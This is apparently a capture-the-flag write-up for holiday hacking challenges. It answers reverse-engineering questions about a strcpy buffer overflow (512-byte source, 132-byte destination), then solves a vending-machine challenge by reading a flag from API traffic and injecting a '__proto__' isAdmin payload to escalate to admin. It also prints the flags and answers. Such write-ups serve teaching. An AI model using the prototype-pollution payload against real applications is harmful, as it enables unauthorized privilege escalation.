![func_block_verification](files/GrandGallery/REfunc_debug.png)

**Step 7: Identify Buffer Sizes**
*Now decompile func_block_verification. This function declares two character buffers. What is the size of the BIGGEST buffer? Enter just the number.*

The size of the biggest buffer is **512**. This is declared in the the line `char local_28c [512];` shown here.

![func_block_verification](files/GrandGallery/REfunc_block_verification.png)

**Step 8: Find the Unsafe Function**
*In func_block_verification, there are two string-handling functions used. One reads input safely with bounds checking, the other copies data WITHOUT bounds checking. What is the name of the UNSAFE function that causes the buffer overflow?*

The unsafe function is **`strcpy`** as seen in the screenshot in the previous step. It performs no bounds checking.

**Step 9: Understand the Vulnerability**
*The vulnerability occurs because strcpy copies from a LARGER buffer to a SMALLER one. What is the size of the destination buffer that is being copied TO? Enter just the number.*

The size of the destination buffer `local_8c` is **132**. This completes the challenge and unlocks the [Buffer Overflow challenge](SubterraneanChamber.md#Buffer%20Overflow) in Subterranean Chamber.

![RE Completed](files/GrandGallery/RECompleted.png)

We are rewarded with another translation, this time for **Inscription 4**.

> **The vessel is released from the frozen ground and launched into the heavens.**


## 5n4ck3y
*Difficulty: 2 snowflakes*
*Vulnerabilities and topics covered: Prototype pollution, privilege escalation*

This vend ticket, picked up in the Antechamber (if the author's notes are accurate), is the starting point is for the 5n4ck3y challenge.

![Vend Ticket](files/GrandGallery/vendticket.png)

Once we have punched the code "1337" and then "Enter" on the vending machine's keypad, the message "CQ CQ DE 5N4CK3Y" shows up on the display and the red panel light starts to flash.

![CQ](files/GrandGallery/cqcq.png)

The message is a reference to the world of ham radio, where the codes "CQ CQ DE" in means "looking for" (CQ sounds like "seek you") and "from". The flashing light (and beeping sound, if speakers are turns on) actually encodes a message in Morse code. We can try to capture this code and proceed to decode it, but it is easier to look at the API traffic. At this point, the endpoint /api/panel/code gets called by the web app and we find the flag **`y0ur4h4ck3rh4rry`** in the response:

```
{"ok":true,"action":"flag","message":"ACCESS GRANTED","flag":"y0ur4h4ck3rh4rry","token":"termSnackey_flag_completed"}
```

Next, we move over to 5n4ck3y's maintenance console and enter `y0ur4h4ck3rh4rry` in the service code text field to power it on.

![Maintenance Console](files/GrandGallery/MaintenanceConsole_cropped.png)

At this point, we only have `guest` access and we want to escalate our privileges to `admin`. Comment found right at the start of this page's js code (`app.js`) offers a clue:

```
/*
 * The maintenance console's front end.
 *
 * The keypad used to live here; it now belongs to the separate panel app. This
 * file is only the challenge UI: power on with the machine's flag, poke at the
 * vault, and pollute the config.
 */

```

Pollute the config! That sounds like prototype pollution, an exploitable method in a challenge from last year's Holiday Hack Challenge (2025, Hack a Gnome). The footnote on the page offers a further clue for the actual name of the flag.

The most straightforward thing to do is to introduce another key `__proto__` in the object shown here for the console preference. Here we inserted `"__proto__": {"isAdmin": true}` into the configuration object, saved our preferences and re-checked vault access.

![Maintenance Console Unlocked](files/GrandGallery/MaintenanceConsoleUnlocked_cropped.png)

![Final Code](files/GrandGallery/MaintenanceConsoleAdmin_cropped.png)

It worked! The vault opened and the vend code `8675309` was provided to us. Entering this code into 5n4ck3y's keypad dispensed our badge and concluded this challenge.

Fitzy Shortstack presents to us the translated glyph on **Inscription 2**:

> **Beneath the mountain, the winter vessel is locked away.**
